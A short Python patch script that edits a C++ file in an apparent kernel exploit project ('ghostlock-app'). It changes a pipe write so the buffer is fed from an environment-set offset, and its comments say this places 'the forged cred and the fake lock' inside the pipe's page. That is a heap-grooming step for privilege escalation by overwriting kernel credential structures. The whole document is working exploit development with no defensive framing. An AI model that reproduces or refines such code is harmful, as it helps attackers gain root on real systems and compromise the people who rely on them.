"""The block base sits 0xE80 into the payload buffer (payload_delta is
negative), so the pipe must be fed from that offset for its page to hold the
forged cred and the fake lock."""
import io

P = r"ghostlock-app\src\core\support\util.cpp"
s = io.open(P, encoding="utf-8").read()

OLD = """                const ssize_t put =
                        write(g_pipe_fds[i][1], skb_buf(), 4096);"""

NEW = """                /* GLK_PIPE_SRC_OFF: buffer offset that the kernel maps to the
                 * block base.  payload_delta is negative, so the block starts
                 * 0xE80 into the buffer; feeding the pipe from there puts the
                 * forged cred and the fake lock inside the pipe's page. */
                const char *src_env = std::getenv("GLK_PIPE_SRC_OFF");
                const size_t src_off =
                        (src_env != nullptr && *src_env != '\\0')
                                ? static_cast<size_t>(std::strtoull(src_env, nullptr, 16))
                                : 0UL;
                const ssize_t put =
                        write(g_pipe_fds[i][1], skb_buf() + src_off, 4096);"""

assert OLD in s, "pipe write anchor missing"
s = s.replace(OLD, NEW, 1)
io.open(P, "w", encoding="utf-8", newline="\n").write(s)
print("patched")
